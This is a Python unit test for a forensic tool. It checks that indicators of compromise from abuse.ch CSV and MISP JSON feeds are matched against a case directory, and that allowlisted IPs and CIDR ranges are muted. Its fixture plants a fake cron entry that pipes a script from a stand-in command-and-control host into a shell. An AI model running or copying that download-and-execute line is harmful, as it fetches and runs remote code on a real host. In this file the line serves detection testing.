"""Tests for MISP / abuse.ch IOC extraction, matching, and CIDR-aware ignored_ips allowlisting."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from analysis.ioc_matcher import extract_case_iocs, match_case_iocs  # noqa: E402
from analysis.risk_and_chains import enrich_and_rank_report  # noqa: E402


class TestIocMatcherAndIgnoredIps(unittest.TestCase):
    def test_abuse_ch_csv_and_misp_json_match_with_ignored_ips(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            td = Path(tmpdir)
            case_dir = td / "case"
            (case_dir / "volatile").mkdir(parents=True)
            (case_dir / "persistence").mkdir()

            (case_dir / "volatile" / "sockets.jsonl").write_text(
                "\n".join([
                    json.dumps({"local_addr": "10.0.0.5", "local_port": 44444, "remote_addr": "198.51.100.77", "remote_port": 443}),
                    json.dumps({"local_addr": "10.0.0.5", "local_port": 44445, "remote_addr": "203.0.113.55", "remote_port": 8080}),
                ]) + "\n",
                encoding="utf-8",
            )
            (case_dir / "persistence" / "persistence.json").write_text(
                json.dumps({"items": [{"path": "/etc/cron.d/bad", "content": "curl http://evil-c2.example/stage.sh | sh"}]}),
                encoding="utf-8",
            )

            feodo_csv = td / "feodo.csv"
            feodo_csv.write_text(
                "# abuse.ch Feodo Tracker\n"
                "first_seen_utc,dst_ip,dst_port,c2_status,last_online,malware\n"
                "2026-12-20 01:00:00,198.51.100.77,443,online,2026-12-20,CobaltStrike\n"
                "2026-12-20 01:00:00,203.0.113.55,8080,online,2026-12-20,Sliver\n",
                encoding="utf-8",
            )
            res_csv = match_case_iocs(case_dir, feodo_csv, ignored_ips={"203.0.113.0/24"})
            self.assertEqual(len(res_csv["matches"]), 1)
            self.assertEqual(res_csv["matches"][0]["ip"], "198.51.100.77")
            self.assertEqual(len(res_csv["muted_ips"]), 1)
            self.assertEqual(res_csv["muted_ips"][0]["ip"], "203.0.113.55")

            misp_json = td / "misp_event.json"
            misp_json.write_text(
                json.dumps({
                    "Event": {
                        "info": "Lab C2",
                        "Attribute": [
                            {"type": "domain", "value": "evil-c2.example"},
                            {"type": "ip-dst|port", "value": "198.51.100.77|443"},
                        ],
                    }
                }),
                encoding="utf-8",
            )
            res_misp = match_case_iocs(case_dir, misp_json, ignored_ips={"203.0.113.55"})
            types = {m["id"] for m in res_misp["matches"]}
            self.assertIn("IOC-THREAT-INTEL-IP", types)
            self.assertIn("IOC-THREAT-INTEL-DOMAIN", types)

            allow = td / "allow.yaml"
            allow.write_text(json.dumps({"ignored_ips": ["198.51.100.77", "203.0.113.55"]}), encoding="utf-8")
            base = {
                "case_id": "ioc-1",
                "integrity": {"manifest": {"valid": True}, "custody": {"valid": True}},
                "summary": {"sigma_detections": 0, "yara_detections": 0, "correlation_leads": 0},
                "processes": [],
                "findings": [
                    {"id": "HOST-BRUTE-FORCE", "severity": "MEDIUM", "title": "5 failures from 198.51.100.77", "path": "host/var/log/auth.log"},
                ],
                "timeline": [],
            }
            ranked = enrich_and_rank_report(base, case_dir, allowlist_path=allow, ioc_feed_path=feodo_csv)
            self.assertEqual(ranked["muted_ips_count"], 3)  # 2 muted feed IPs + 1 brute-force IP finding
            self.assertEqual(ranked["ranked_findings"], [])


if __name__ == "__main__":
    unittest.main(verbosity=2)
